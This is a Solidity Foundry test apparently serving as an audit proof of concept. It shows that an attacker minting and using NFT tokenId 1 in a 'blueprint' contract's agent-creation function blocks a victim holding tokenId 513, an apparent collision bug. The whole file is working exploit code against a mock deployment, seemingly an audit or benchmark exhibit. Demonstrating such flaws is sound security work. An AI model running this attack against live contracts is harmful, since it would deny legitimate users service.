// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9105_L02_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = vm.addr(0xA11CE);
        address victim1 = vm.addr(0xB0B);
        address victim2 = vm.addr(0xCAFE);

        blueprint.addWhitelistAddress(attacker);
        blueprint.addWhitelistAddress(victim1);
        blueprint.addWhitelistAddress(victim2);

        nft.mint(attacker, 1);
        nft.mint(victim1, 257);
        nft.mint(victim2, 513);

        _attacker(attacker);

        string memory prop = "proposal";
        string memory url = "app.crestal.network";

        // Probe 1: victim1 with tokenId 257 succeeds
        bytes32 pid1 = keccak256("p1");
        bytes memory sig1 = _sign(0xB0B, pid1, prop, url);
        vm.prank(victim1);
        bool okBefore = _probe("nftCollision", address(blueprint), abi.encodeWithSignature(
            "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
            pid1, prop, address(0), url, 257, sig1
        ));
        assertTrue(okBefore, "probe1 failed");

        // Attack: attacker with tokenId 1
        bytes32 pid2 = keccak256("p2");
        bytes memory sigA = _sign(0xA11CE, pid2, prop, url);
        vm.prank(attacker);
        blueprint.createAgentWithWhitelistUsersWithSig(pid2, prop, address(0), url, 1, sigA);

        // Probe 2: victim2 with tokenId 513 should revert if collision
        bytes32 pid3 = keccak256("p3");
        bytes memory sig2 = _sign(0xCAFE, pid3, prop, url);
        vm.prank(victim2);
        bool okAfter = _probe("nftCollision", address(blueprint), abi.encodeWithSignature(
            "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
            pid3, prop, address(0), url, 513, sig2
        ));
        assertFalse(okAfter, "victim2 not blocked");
    }

    function _sign(uint256 pk, bytes32 pid, string memory prop, string memory url) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
